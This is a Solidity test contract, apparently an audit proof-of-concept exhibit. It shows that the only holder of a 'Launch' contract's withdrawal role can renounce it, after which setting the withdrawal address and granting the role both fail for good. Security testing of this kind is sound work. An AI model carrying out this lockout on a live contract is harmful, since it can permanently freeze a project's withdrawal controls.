// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address withdrawalMember = launch.withdrawalAddress();
        _attacker(withdrawalMember);

        bytes32 role = launch.WITHDRAWAL_ROLE();
        assertEq(launch.getRoleMemberCount(role), 1, "expected one withdrawal member");

        bytes memory dataBefore = abi.encodeWithSelector(
            Launch.setWithdrawalAddress.selector, address(0xBEEF)
        );
        vm.prank(withdrawalMember);
        bool okBefore = _probe("setWithdrawalAddress", address(launch), dataBefore);
        assertTrue(okBefore, "before probe failed");

        vm.prank(withdrawalMember);
        launch.renounceRole(role, withdrawalMember);

        assertEq(launch.getRoleMemberCount(role), 0, "role not empty");

        bytes memory dataAfter = abi.encodeWithSelector(
            Launch.setWithdrawalAddress.selector, address(0xCAFE)
        );
        vm.prank(withdrawalMember);
        bool okAfter = _probe("setWithdrawalAddress", address(launch), dataAfter);
        assertFalse(okAfter, "after probe succeeded");

        vm.prank(withdrawalMember);
        (bool grantOk, ) = address(launch).call(
            abi.encodeWithSelector(launch.grantRole.selector, role, address(0xDEAD))
        );
        assertFalse(grantOk, "grantRole succeeded");
    }
}
